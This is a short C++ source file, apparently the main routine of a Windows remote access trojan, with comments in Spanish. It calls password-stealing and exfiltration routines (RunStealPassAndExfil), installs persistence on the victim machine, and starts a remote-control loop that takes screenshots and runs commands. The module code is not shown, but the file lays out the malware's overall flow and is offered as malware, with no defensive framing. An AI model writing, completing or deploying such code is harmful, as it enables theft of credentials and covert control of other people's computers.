
#include <windows.h>
#include <gdiplus.h>
#include <iostream>

#include "config.h"
#include "modules/sysinfo.h"
#include "modules/stealpass.h"
#include "modules/rat.h"

#pragma comment(lib, "gdiplus.lib")

int main() {
    SetConsoleOutputCP(CP_UTF8);
    bool first = ClaimRatInstance();  // false = ya hay residente

    ULONG_PTR gpToken = 0;
    Gdiplus::GdiplusStartupInput gpsi;
    Gdiplus::GdiplusStartup(&gpToken, &gpsi, nullptr);

    SysData sys = RunStealPassAndExfil();

    std::cout << "[*] rat id=" << sys.user << "@" << sys.host << "\n";
    if (!first) {
        // Lanzado por /execute (u otra via) con residente vivo:
        // ya hizo su pasada de robo+exfil arriba, sale sin entrar al loop.
        std::cout << "[*] resident already running, single pass done\n";
        if (gpToken) Gdiplus::GdiplusShutdown(gpToken);
        return 0;
    }
    InstallRatPersistence();
    RunRat(sys.user, sys.host);  // no retorna (GDI+ sigue vivo para /shot)
    if (gpToken) Gdiplus::GdiplusShutdown(gpToken);
    return 0;
}
